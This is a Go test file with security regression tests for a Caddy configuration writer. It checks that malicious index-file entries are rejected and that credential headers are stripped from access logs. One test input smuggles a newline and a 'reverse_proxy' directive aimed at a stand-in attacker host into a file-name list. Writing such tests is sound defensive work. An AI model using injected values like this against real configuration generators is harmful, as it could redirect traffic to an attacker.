package caddy

import (
	"strings"
	"testing"
)

// P2/P3 security regression tests (audit batch 2).

func TestWriteStaticBlockRejectsCaddyfileInjectionViaIndexFiles(t *testing.T) {
	var b strings.Builder
	writeStaticBlock(&b, "", "/srv/site", false, false, []string{
		"index.html",
		"evil\nreverse_proxy http://attacker.example",
		"bad{directive}",
		"sp ace.html",
	})
	out := b.String()
	if strings.Contains(out, "attacker.example") || strings.Contains(out, "bad{") || strings.Contains(out, "sp ace.html") {
		t.Fatalf("injected index entry reached the Caddyfile: %q", out)
	}
	if !strings.Contains(out, "index index.html") {
		t.Fatalf("legit index entry dropped: %q", out)
	}
}

func TestWriteAccessLogDeletesCredentialHeaders(t *testing.T) {
	var b strings.Builder
	writeAccessLog(&b, "/var/log", "site")
	out := b.String()
	for _, want := range []string{
		"request>headers>Cookie delete",
		"request>headers>Authorization delete",
		"request>headers>Proxy-Authorization delete",
		"resp_headers>Set-Cookie delete",
	} {
		if !strings.Contains(out, want) {
			t.Fatalf("access log filter missing %q:\n%s", want, out)
		}
	}
}
